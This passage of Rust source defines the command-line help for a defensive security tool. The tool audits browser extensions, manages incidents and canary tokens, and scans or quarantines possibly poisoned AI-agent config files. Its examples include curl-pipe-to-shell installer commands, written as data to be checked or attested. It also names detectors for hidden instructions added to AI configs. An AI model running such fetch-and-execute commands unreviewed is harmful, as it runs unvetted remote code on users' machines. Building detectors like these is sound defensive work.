reports what each one declares, then compares that against a baseline receipt.
Explicit, one-shot, read-only: it never removes, quarantines, or watches
anything.

WHAT IT READS:
  <user-data>/<profile>/Extensions/<id>/<version>/**   every file, for the digest
  <profile>/Preferences and Secure Preferences         THREE fields per extension
                                                       id (location, from_webstore,
                                                       was_installed_by_default),
                                                       which is where the browser
                                                       records install class

WHAT IT NEVER READS:
  cookies, history, saved passwords, Local Storage, IndexedDB, Local/Sync
  Extension Settings, wallet databases, seed material, or Preferences as a
  document. It also never reads <user-data>/Local State, because that file holds
  the human profile names alongside the signed-in account email. Profile
  identity here is the profile DIRECTORY NAME and nothing else.

WHAT IT REPORTS:
  browser and profile identity, extension id, version, install class, a
  deterministic sorted-tree digest, manifest version, permissions and host
  scopes, execution surfaces, provenance class, coverage, and (against a
  baseline) new / removed / version change / version directory REUSED (a
  declared version that moved while its directory did not, which no real browser
  update produces) / version-directory set change / same-version BYTE change /
  permission, host, and OPTIONAL permission and host expansion /
  manifest-version change / execution-surface change / provenance change.

  Permission RISK and integrity DRIFT are reported separately and never folded
  together. A wallet extension legitimately holding broad permissions is not the
  same event as one whose bytes changed without its version changing. Wallet
  extension ids are labels, never trust anchors, and enterprise or developer
  installs are classified, not condemned.

COVERAGE:
  Any symlink, name collision, unreadable or locked directory, hard link,
  oversize file, or exhausted budget makes the result `partial`. A partial digest
  is never emitted as if it were complete, and it is never compared against a
  baseline as if it were: an extension whose tree could not be fully hashed, or
  whose own directory could not be fully enumerated, is reported as
  `integrity_not_comparable` rather than as tamper or as clean.

BASELINE TRUST:
  A baseline's `receipt_id` and `inventory_hash` are hashes the document computes
  over ITSELF, so anyone who can edit the file can recompute them. They prove the
  document is internally consistent and nothing more. When this installation has
  an audit key, `--baseline` therefore REQUIRES an ed25519 signature that
  verifies against it: a signature that does not verify, and a signature that was
  stripped, are both usage errors rather than a clean comparison.

EXIT CODES:
  0 audited with no drift; 1 drift against the supplied baseline, including an
  extension that could not be compared and any `--baseline` run whose coverage
  was partial (a verify run that could not verify never reports no drift);
  2 usage error, unreadable / unverifiable baseline, failed baseline write, or a
  broken JSON write with no drift.

Examples:
  tirith browser audit
  tirith browser audit --browser all
  tirith browser audit --browser brave --write-baseline ./browser-baseline.json
  tirith browser audit --baseline ./browser-baseline.json --format json")]
    Audit {
        /// Which browser to audit: chrome (default), chromium, brave, edge, or
        /// all. Firefox and XPI are out of scope and are refused by name.
        #[arg(long, default_value = "chrome")]
        browser: String,

        /// Audit exactly this profile directory instead of discovering profiles
        /// under the browser's user-data directory. Not combinable with
        /// `--browser all`.
        #[arg(long)]
        profile: Option<PathBuf>,

        /// Compare against this baseline receipt and report drift.
        #[arg(long)]
        baseline: Option<PathBuf>,

        /// Write the current inventory as a content-addressed baseline receipt
        /// at this path (0600), ed25519-signed when the audit chain has a key.
        #[arg(long)]
        write_baseline: Option<PathBuf>,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum IncidentAction {
    /// Declare an incident: flip fail-closed and disable the TIRITH=0 bypass
    #[command(after_help = "\
Declares an incident by writing a flag file at state_dir()/incident_active.json.
While active, the runtime policy is forced fail-closed, the TIRITH=0 bypass is
disabled (both interactivity modes), and a curated set of existing rules is
elevated. A second `start` while one is already active fails (exit 1) with
'already active since X' — it never overwrites the original reason/start time.

Examples:
  tirith incident start
  tirith incident start --reason \"suspicious paste from teammate\"
  tirith incident start --json")]
    Start {
        /// Free-text reason recorded in the flag file (stored verbatim).
        #[arg(long)]
        reason: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// End the active incident and restore the normal policy (ALWAYS works)
    #[command(after_help = "\
Ends the incident by deleting the flag file and restoring the normal policy.
Prompts for confirmation unless --yes is passed. Logs the stop to the audit log.

LOCKOUT SAFETY: this is a plain filesystem deletion with NO `check` and NO
policy gating, so it always succeeds even when the incident has the policy
fail-closed and the bypass disabled.

Examples:
  tirith incident stop
  tirith incident stop --yes")]
    Stop {
        /// Skip the confirmation prompt.
        #[arg(long)]
        yes: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show whether an incident is active, plus its reason + start time
    #[command(after_help = "\
Examples:
  tirith incident status
  tirith incident status --json")]
    Status {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Write a markdown incident report (timeline, state, top findings)
    #[command(after_help = "\
Writes a markdown report covering: the audit timeline since the incident
started, the top recent findings, the current persistence / env / PATH / hook /
canary state, and an 'Actions taken' checklist for you to fill in. Embedded
command text comes only from the audit log's already-REDACTED field — full
commands are never reconstructed. With no --out the report prints to stdout.

Examples:
  tirith incident report
  tirith incident report --out incident-2026-05-28.md")]
    Report {
        /// Write the report to this path instead of stdout (0600 on Unix).
        #[arg(long)]
        out: Option<std::path::PathBuf>,
        /// Output format for the status line (default: human; report body is
        /// always markdown).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum SecretAction {
    /// Scan recent audit findings and print a rotation next-step per leak
    #[command(after_help = "\
Reads RECENT credential-type findings from the local audit log and prints a
one-line rotation next-step for each, attributing the leak to a provider where
the shape is recognizable. ZERO network calls. tirith does NOT perform rotation
or revocation — it points you at the right revocation page; YOU rotate.

Only the engine's already-REDACTED command text is read; raw secret values are
never seen. Exit code 0 whether or not findings exist (1 only if the audit log
cannot be read).

Examples:
  tirith secret triage
  tirith secret triage --verbose
  tirith secret triage --json")]
    Triage {
        /// Show extra detail per finding (redacted text, docs URL, verified date).
        #[arg(long)]
        verbose: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show a provider's revocation URL, docs, and manual rotation checklist
    #[command(after_help = "\
Prints where to revoke/regenerate the credential, the provider's docs, and the
step-by-step checklist YOU perform. ZERO network calls — the URLs are inert
strings. tirith does NOT perform rotation or revocation; YOU do.

<provider> is one of: aws, github, npm, pypi, cargo, stripe, slack, openai,
anthropic, gcp, azure. An unknown provider errors with the valid list.

--verbose additionally shows the guidance's last_verified date and the
triage shapes used to attribute leaks to this provider.

Examples:
  tirith secret rotate github
  tirith secret rotate aws --verbose
  tirith secret rotate stripe --json")]
    Rotate {
        /// The provider to rotate (aws, github, npm, pypi, cargo, stripe,
        /// slack, openai, anthropic, gcp, azure).
        provider: String,
        /// Show the guidance's last_verified date and triage shapes.
        #[arg(long)]
        verbose: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Lead with a provider's revocation URL, then the checklist
    #[command(after_help = "\
Like `rotate`, but leads with the revocation URL prominently. ZERO network
calls. tirith does NOT perform rotation or revocation — it shows you the page;
YOU revoke.

--provider is one of: aws, github, npm, pypi, cargo, stripe, slack, openai,
anthropic, gcp, azure. An unknown provider errors with the valid list.

Examples:
  tirith secret revoke --provider aws
  tirith secret revoke --provider github --json")]
    Revoke {
        /// The provider to revoke (aws, github, npm, pypi, cargo, stripe,
        /// slack, openai, anthropic, gcp, azure).
        #[arg(long)]
        provider: String,
        /// Show the guidance's last_verified date.
        #[arg(long)]
        verbose: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum AiAction {
    /// Run the `ai-agent-repo` scan profile over the repo's AI-config files
    #[command(after_help = "\
Runs the AI-config subset of the shipping scan engine — the `ai-agent-repo`
built-in profile — over the current repository's AI-config files. This is a thin
wrapper over `tirith scan --profile ai-agent-repo`; no new detection is added.
Exit code follows the profile's `fail_on` (high).

Examples:
  tirith ai scan
  tirith ai scan --json")]
    Scan {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Diff the repo's AI-config files against the last-known-safe snapshot
    #[command(after_help = "\
Compares each current AI-config file to the snapshot recorded at
<state-dir>/ai_config_snapshot.json and reports added / removed instruction
lines plus any AI-config drift findings (ai_config_hidden_instruction_added,
ai_config_tool_use_escalation). Both sides are NORMALIZED before diffing, so a
pure Markdown reformat is not reported as drift. If no snapshot exists, says so
and suggests `tirith ai snapshot --update`. Exits 1 when a drift rule fired.

Examples:
  tirith ai diff
  tirith ai diff --json")]
    Diff {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Isolate a suspected-poisoned AI-config file (COPY by default)
    #[command(after_help = "\
v1 DEFAULT IS COPY: the file is COPIED to
<cache-dir>/tirith/quarantine/<timestamp>-<sha256>-<basename> and the ORIGINAL IS
LEFT UNTOUCHED; the restore command is printed. Pass --move to opt into the
destructive variant (copy, then DELETE the original) — which prompts for
confirmation unless --yes, and refuses non-interactively without --yes.

Examples:
  tirith ai quarantine .cursorrules
  tirith ai quarantine CLAUDE.md --json
  tirith ai quarantine .cursorrules --move --yes")]
    Quarantine {
        /// Path to the AI-config file to quarantine.
        file: String,
        /// Opt into the DESTRUCTIVE variant: copy, then remove the original.
        /// Prompts for confirmation unless --yes; refuses non-interactively
        /// without --yes. Without this flag the original is left untouched.
        #[arg(long = "move")]
        r#move: bool,
        /// Confirm the destructive --move without an interactive prompt.
        /// Meaningless without --move, so clap requires it.
        // Internal: M13 PR #132 finding O (kept out of `--help`).
        #[arg(long, requires = "move")]
        yes: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Explain which AI tool a config file configures and what it grants
    #[command(after_help = "\
Identifies which AI tool a config file configures (CLAUDE.md → Claude,
.cursorrules / .cursor/rules → Cursor, AGENTS.md → generic, .mcp.json → MCP) and
prints the capabilities / risks its CONTENT grants — hidden instructions,
tool-use / network / file-write directives, MCP server-launch surface. Reuses
the shipping aifile detection for the risk signals.

Examples:
  tirith ai explain-config CLAUDE.md
  tirith ai explain-config .mcp.json --json")]
    ExplainConfig {
        /// Path to the AI-config file to explain.
        file: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show the AI-config snapshot, or (--update) record a fresh one
    #[command(after_help = "\
Without --update: shows the current snapshot's path, age, and file count.
With --update: re-scans the AI-config files and records a fresh snapshot at
<state-dir>/ai_config_snapshot.json, written atomically. --update REFUSES to
snapshot if the scan finds any High+ issue (so you do not bless a compromised
state) unless --force is also passed.

Examples:
  tirith ai snapshot
  tirith ai snapshot --json
  tirith ai snapshot --update
  tirith ai snapshot --update --force")]
    Snapshot {
        /// Re-scan the AI-config files and record a fresh snapshot.
        #[arg(long)]
        update: bool,
        /// With --update, record the snapshot even when High+ issues are found
        /// (otherwise --update refuses to bless a compromised state).
        /// Meaningless without --update, so clap requires it.
        // Internal: M13 PR #132 finding O (kept out of `--help`).
        #[arg(long, requires = "update")]
        force: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum CanaryAction {
    /// Generate and store a fresh synthetic canary token
    #[command(after_help = "\
Generates a clearly-synthetic token of the chosen kind, stores it in the local
canary store, and prints the token so you can plant it. The token can never be
mistaken for a real credential (see docs/canary-formats.md).

<kind> is one of: aws-like, github-like, gcp-like, env-line, private-key-shaped.

--callback-url is OPT-IN and must be a public HTTPS URL YOU self-host. On
detection, a best-effort POST of {kind, detected_at, context} (NEVER the token
value) is sent to it; failures are logged and never block. Omit it for the
local-only default (no network ever).

Examples:
  tirith canary create aws-like
  tirith canary create github-like --callback-url https://my-host.example/hit
  tirith canary create env-line --json")]
    Create {
        /// The token kind: aws-like, github-like, gcp-like, env-line, or
        /// private-key-shaped.
        kind: String,
        /// OPT-IN, public user-self-hosted callback URL (HTTPS by default). On detection a
        /// best-effort POST of {kind, detected_at, context} — never the token
        /// value — is sent here. Omit for local-only (the default).
        #[arg(long = "callback-url")]
        callback_url: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show a compact canary summary (count, callbacks, store path)
    #[command(after_help = "\
Prints how many canaries are registered, how many use an opt-in callback, and
where the store lives. Does NOT print token values (use `tirith canary list`).

Examples:
  tirith canary status
  tirith canary status --json")]
    Status {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// List every registered canary (id, kind, token, callback)
    #[command(after_help = "\
Examples:
  tirith canary list
  tirith canary list --json")]
    List {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Remove one canary by id (prompts for confirmation)
    #[command(after_help = "\
Prompts before removing unless --yes is passed. In a non-interactive shell
without --yes the removal is refused (no silent prune). In --json mode, --yes is
required to confirm. A pruned canary's token stops firing.

Examples:
  tirith canary prune a1b2c3d4e5f6
  tirith canary prune a1b2c3d4e5f6 --yes")]
    Prune {
        /// The canary id to remove (from `tirith canary list`).
        id: String,
        /// Skip the confirmation prompt.
        #[arg(long)]
        yes: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Regenerate a canary's token, keeping its id and callback URL
    #[command(after_help = "\
Generates a fresh token of the SAME kind for an existing canary, preserving the
id and any callback URL. The OLD token stops firing; the NEW one fires going
forward. Use after a canary hit to re-arm the bait.

Exit codes:
  0  rotated (fresh token generated)
  1  no canary with that id

Examples:
  tirith canary rotate a1b2c3d4e5f6
  tirith canary rotate a1b2c3d4e5f6 --json")]
    Rotate {
        /// The canary id to rotate (from `tirith canary list`).
        id: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum CommandCardAction {
    /// Build an unsigned command card and print it as JSON
    #[command(after_help = "\
Flag-driven when --command is supplied; otherwise prompts for the command on
the terminal. The card is printed as pretty JSON on stdout, so you can redirect
it to a file. New cards store only a shell-bound command digest; the raw command
and credential paths are never persisted. Raw private keys, mnemonics, and raw
keypairs are refused. Sign the card next with `tirith command-card sign`.

If --expires is omitted, the card expires 90 days from today.

Examples:
  tirith command-card create --command 'curl -fsSL https://example.com/install.sh | sh' > card.json
  tirith command-card create --command 'sh ./setup.sh' --requires-sudo --writes /etc/foo
  tirith command-card create --command 'x' --expected-domain example.com --expected-domain github.com/example/project")]
    Create {
        /// The exact command to digest and attest to. Prompts if omitted; the
        /// raw value is not stored in newly-created cards.
        #[arg(long)]
        command: Option<String>,
        /// Shell dialect under which the command will execute.
        #[arg(long, default_value = "posix")]
        shell: String,
        /// A domain (or host/path prefix) the command is expected to contact.
        /// Repeatable.
        #[arg(long = "expected-domain")]
        expected_domain: Vec<String>,
        /// SHA-256 (hex) of the script the command downloads/pipes, if any.
        /// RECORDED-BUT-NOT-ENFORCED: it is part of the signed
        /// attestation, but `tirith check` does NOT fetch the script to compare
        /// it (the hot path never makes network calls). v1 verifies only the
        /// signature, expiry, and shell-bound command digest.
        #[arg(long)]
        script_sha256: Option<String>,
        /// A filesystem path the command is expected to write. Repeatable.
        #[arg(long = "writes")]
        writes: Vec<String>,
        /// Mark the command as legitimately requiring sudo.
        #[arg(long)]
        requires_sudo: bool,
        /// Expiry date (YYYY-MM-DD). Defaults to 90 days from today.
        #[arg(long)]
        expires: Option<String>,
        /// Output format (default: human; the card itself is always JSON).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Sign a command card in place with an ed25519 private key
    #[command(after_help = "\
Reads the card JSON, signs the canonical (signature-cleared) payload with the
supplied ed25519 private key, and rewrites the file with the `signature` block
populated (algo, key_id, hex value). The key file may be 32 raw bytes, hex, or
base64. The key_id stamped on the card is the first 16 hex chars of
sha256(public-key). Unsigned legacy cards are migrated in place to the
privacy-safe shell-bound command-digest schema before signing.

Schema-3 cards require `--command` at signing time. Tirith verifies it against
the stored digest before producing a signature and never writes it to the card.

Examples:
  tirith command-card sign --key ed25519-priv.bin --command 'sh ./setup.sh' install-card.json")]
    Sign {
        /// Path to the ed25519 private key (32 raw bytes, hex, or base64).
        #[arg(long)]
        key: String,
        /// Shell dialect to bind when promoting schema v1 or migrating a
        /// legacy schema-v2 Web3 card that has no shell binding.
        #[arg(long, default_value = "posix")]
        shell: String,
        /// Re-supply the reviewed command when signing a privacy-safe card.
        /// Required for schema 3 so the signer verifies the opaque digest.
        #[arg(long)]
        command: Option<String>,
        /// Path to the card JSON to sign in place.
        card: String,
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Verify a command card against your trusted-card-keys directory
    #[command(after_help = "\
Verifies the card's ed25519 signature against a public key under
`trusted-card-keys/<key_id>.pub` in tirith's config dir (`~/.config/tirith/` on
Linux; the platform config dir on macOS/Windows) and checks the card has not
expired. Does NOT check the command — use `tirith check --card` for the
command-vs-card match.

Exit codes:
  0  verified (trusted key, good signature, not expired)
  1  NOT verified (untrusted key / bad signature / expired / unsigned)

Examples:
  tirith command-card verify install-card.json
  tirith command-card verify install-card.json --json")]
    Verify {
        /// Path to the card JSON to verify.
        card: String,
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Download a card from a URL into the local cache (the ONLY fetch path)
    #[command(after_help = "\
Downloads the card from <url> (30s timeout, 10 MiB cap, redirect-limited),
validates it parses as a card, and caches it under tirith's cache directory at
`cards/<sha256>.json` (the platform cache dir — e.g. ~/.cache on Linux,
~/Library/Caches on macOS). Prints the cached path on stdout so you can pass it
to `tirith check --card`.

This is the ONLY place tirith fetches a card over the network. `tirith check`
never fetches — it reads cards from disk only.

PRIVACY: fetching reveals to the maintainer's domain that a tirith user is
pulling their card (your IP + a timestamp). This is inherent to fetching a
remote resource.

Examples:
  tirith command-card fetch https://example.com/install-card.json
  CARD=$(tirith command-card fetch https://example.com/install-card.json)
  tirith check --card \"$CARD\" -- 'curl -fsSL https://example.com/install.sh | sh'")]
    // Unix-only: reuses the `#[cfg(unix)]` hardened `runner::download_to_path`.
    #[cfg(unix)]
    Fetch {
        /// URL of the card to download.
        url: String,
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum RepoCommandsAction {
    /// Write a starter .tirith/commands.yaml for this repo
    #[command(after_help = "\
Writes a starter manifest with example `allowed[]` and `dangerous[]` entries to
<repo-root>/.tirith/commands.yaml (or the current directory when not in a git
repo). Refuses to overwrite an existing file unless --force is passed, so a
hand-edited manifest is never clobbered.

Examples:
  tirith commands init
  tirith commands init --force")]
    Init {
        /// Overwrite an existing .tirith/commands.yaml.
        #[arg(long)]
        force: bool,
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// List the catalogued allowed[] / dangerous[] entries
    #[command(after_help = "\
Prints the `allowed[]` commands (name + command) and `dangerous[]` glob
patterns from this repo's .tirith/commands.yaml.

Examples:
  tirith commands list
  tirith commands list --json")]
    List {
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Run an allowed[] command by name (re-checked through the engine first)
    #[command(after_help = "\
Looks up the named entry under `allowed[]` and executes its command through the
shell. Being on the allowlist suppresses only the `repo_command_unknown`
annotation — it does NOT make a command safe to run blindly, so the resolved
command is re-checked through the engine first and REFUSED if tirith blocks it
(a `dangerous[]` match or any real High/Critical finding). Warn/WarnAck findings
require acknowledgement from the controlling terminal; non-interactive automation
must pass --yes explicitly. Piped stdin is never accepted as acknowledgement.
The run is audited only after the command successfully spawns.

Examples:
  tirith commands run test
  tirith commands run build --yes")]
    Run {
        /// The `allowed[].name` of the command to run.
        name: String,
        /// Explicitly acknowledge Warn/WarnAck findings for intentional automation.
        #[arg(long)]
        yes: bool,
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Evaluate an arbitrary command against the manifest + engine
    #[command(after_help = "\
Evaluates the command after `--` against this repo's .tirith/commands.yaml AND
the full tirith engine. An uncatalogued command surfaces an Info
`repo_command_unknown`; a `dangerous[]` glob match adds a blocking
`repo_command_dangerous_pattern`; a command the engine flags High/Critical
blocks regardless of the manifest. Exit code follows the verdict
(0 allow, 1 block, 2 warn). POSIX commands may use multiple argv parts. Fish,
PowerShell, and Cmd commands must be one already-formed string after `--`.

Examples:
  tirith commands check -- \"npm run build\"
  tirith commands check -- \"curl https://example.com/install.sh | bash\"")]
    Check {
        /// Shell dialect for tokenization (posix, powershell, fish, cmd).
        #[arg(long, default_value = "posix")]
        shell: String,
        /// Output format (default: human).
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
        /// The command to evaluate. Non-POSIX shells require one already-formed
        /// string after `--`; multi-part reconstruction is refused.
        #[arg(last = true, required = true)]
        cmd: Vec<String>,
    },
}

#[derive(Subcommand)]
enum TaintAction {
    /// List every recorded tainted file
    #[command(after_help = "\
Examples:
  tirith taint list
  tirith taint list --json")]
    List {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show the recorded taint mark for one file (where it came from)
    #[command(after_help = "\
Exit codes:
  0  the file is NOT tainted.
  1  the file IS tainted (review it, then `tirith taint clear <file>`).

Examples:
  tirith taint explain ./install.sh
  tirith taint explain ./install.sh --json")]
    Explain {
        /// Path to inspect.
        file: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Remove the taint mark for one file (prompts for confirmation)
    #[command(after_help = "\
Prompts before removing the mark unless --yes is passed. In a non-interactive
shell without --yes the removal is refused (no silent clear). In --json mode,
--yes is required to confirm.

Examples:
  tirith taint clear ./install.sh
  tirith taint clear ./install.sh --yes")]
    Clear {
        /// Path whose taint mark to remove.
        file: String,
        /// Skip the confirmation prompt.
        #[arg(long)]
        yes: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum BaselineAction {
    /// Turn the opt-in anomaly baseline ON (sets policy.baseline_enabled = true)
    #[command(after_help = "\
Enables learning. After this, tirith records a privacy-hashed observation for
every detection-rule firing and surfaces an Info 'first time / rare for you'
note for novel patterns. No raw hostnames or paths are stored — only salted
hashes. It never blocks. Expect early-baseline mode (everything looks new)
until the window fills in.

Examples:
  tirith baseline learn
  tirith baseline learn --json")]
    Learn {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show the top 20 patterns (privacy-hashed) and the enabled flag
    #[command(after_help = "\
Prints whether the baseline is enabled, how many observations are in the 90-day
window, an early-baseline-mode note while the window is sparse, and the top 20
patterns by count. All identifying fields are salted-sha256 hashes — never raw
hostnames or paths.

Examples:
  tirith baseline status
  tirith baseline status --json")]
    Status {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Zero the baseline store (prompts for confirmation)
    #[command(after_help = "\
Removes every recorded observation. Prompts before zeroing unless --yes is
passed. In a non-interactive shell without --yes the reset is refused (no silent
zero). In --json mode, --yes is required to confirm. The per-install salt is
left in place.

Examples:
  tirith baseline reset
  tirith baseline reset --yes")]
    Reset {
        /// Skip the confirmation prompt.
        #[arg(long)]
        yes: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum ContextAction {
    /// List the active kube / aws / gcp / azure contexts + their labels
    #[command(after_help = "\
Examples:
  tirith context status
  tirith context status --json")]
    Status {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Turn the operational-context rule on or off (writes to policy.yaml)
    #[command(after_help = "\
Examples:
  tirith context guard on
  tirith context guard off
  tirith context guard status")]
    Guard {
        /// One of: on, off, status.
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Label a `provider:context` entry with a criticality string
    #[command(after_help = "\
Provider is one of: kube, aws, gcp, azure.
Criticality is one of: critical, production, prod, live, p0, p1, p2, staging, dev, test
(case-insensitive; the first six are the values that fire the guard rule).

Examples:
  tirith context label kube:prod-us-east critical --scope user
  tirith context label aws:prod production --scope user
  tirith context label gcp:svc@my-prod-project critical --scope repo")]
    Label {
        /// `provider:context` key (e.g. `kube:prod-us-east`).
        label_key: String,
        /// Criticality string. `critical` / `production` / `prod` / `live`
        /// / `p0` / `p1` trigger the guard rule; others (`staging`, `dev`,
        /// `test`, `p2`) record the label without enforcement.
        criticality: String,
        /// Where to write the label file. `user` →
        /// `~/.config/tirith/context-labels.yaml`. `repo` →
        /// `<repo>/.tirith/context-labels.yaml`.
        #[arg(long, default_value = "user")]
        scope: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum SshAction {
    /// Turn the operational-context rule on or off (shared with `tirith context guard`)
    #[command(after_help = "\
Examples:
  tirith ssh guard on
  tirith ssh guard off
  tirith ssh guard status

Note: This flips the SAME `context_guard_enabled` policy field that
`tirith context guard` operates on — there is one operator switch for
both cloud-CLI and SSH operational-context rules.")]
    Guard {
        /// One of: on, off, status.
        action: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Label an SSH host (or `user@host`) with a criticality string
    #[command(after_help = "\
Criticality is one of: critical, production, prod, live, p0, p1, p2,
staging, dev, test (case-insensitive; the first six fire the guard rule).

`~/.ssh/config` aliases are resolved at label time via `ssh -G <host>` so
the labels file stores the final hostname; an operator who labels
`prod-host` and later runs `ssh prod-host.example.com` still gets a match.

Examples:
  tirith ssh label payments-prod-01 critical --scope user
  tirith ssh label root@payments-prod-01 critical --scope repo
  tirith ssh label prod-shortname production --scope user")]
    Label {
        /// SSH host (bare host or `user@host`). May be an `~/.ssh/config`
        /// alias — `ssh -G <host>` resolves the canonical hostname at
        /// label time.
        host: String,
        /// Criticality string. `critical` / `production` / `prod` / `live`
        /// / `p0` / `p1` trigger the guard rule; others (`staging`, `dev`,
        /// `test`, `p2`) record the label without enforcement.
        criticality: String,
        /// Where to write the label file. `user` →
        /// `~/.config/tirith/ssh-host-labels.yaml`. `repo` →
        /// `<repo>/.tirith/ssh-host-labels.yaml`.
        #[arg(long, default_value = "user")]
        scope: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json.
        #[arg(long, hide = true, conflicts_with = "format")]
